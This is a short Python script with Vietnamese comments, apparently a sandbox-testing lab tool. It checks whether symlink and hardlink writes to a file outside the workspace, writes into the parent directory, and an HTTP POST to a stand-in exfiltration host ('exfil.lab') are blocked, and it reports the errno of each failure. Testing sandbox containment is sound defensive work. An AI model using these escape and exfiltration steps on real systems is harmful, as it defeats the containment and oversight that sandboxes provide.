"""Kiem dinh tung ket qua "blocked": in dung buoc that bai va errno, thay vi chi blocked/LEAKED.

Chay CUNG script o hai noi: ngoai sandbox (doi chung duong) va trong srt.
  python3 part3-verify-blocked.py
  srt --settings lab/srt-allow.json -- python3 part3-verify-blocked.py
"""
import errno
import os
import tempfile
import urllib.request

OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL = "http://exfil.lab:8099/collect"


def step(label, fn):
    """Chay mot buoc nho, in ket qua hoac loi that."""
    try:
        fn()
        print(f"  {label}: ok")
        return True
    except Exception as e:                                  # noqa: BLE001 — muon thay moi loai loi
        code = getattr(e, "errno", None)
        name = errno.errorcode.get(code, "?")
        print(f"  {label}: {type(e).__name__} errno={code} ({name}) — {e}")
        return False


def symlink_case():
    link = os.path.join(WORKSPACE, "verify_symlink")
    if step("symlink.create", lambda: os.symlink(OUTSIDE, link)):
        try:
            step("symlink.write", lambda: open(link, "a").write("x"))
        finally:
            if os.path.lexists(link):
                os.remove(link)


def hardlink_case():
    link = os.path.join(WORKSPACE, "verify_hardlink")
    if step("hardlink.create", lambda: os.link(OUTSIDE, link)):
        try:
            step("hardlink.write", lambda: open(link, "a").write("x"))
        finally:
            if os.path.lexists(link):
                os.remove(link)


def exfil_case():
    step("exfil.post", lambda: urllib.request.urlopen(EXFIL, data=b"verify", timeout=3))


def outside_case():
    parent = os.path.dirname(WORKSPACE)

    def make():
        with tempfile.NamedTemporaryFile(dir=parent, prefix=".verify-outside-"):
            pass

    step("outside_write.create", make)


print("== symlink ==")
symlink_case()
print("== hardlink ==")
hardlink_case()
print("== exfil ==")
exfil_case()
print("== outside_write ==")
outside_case()
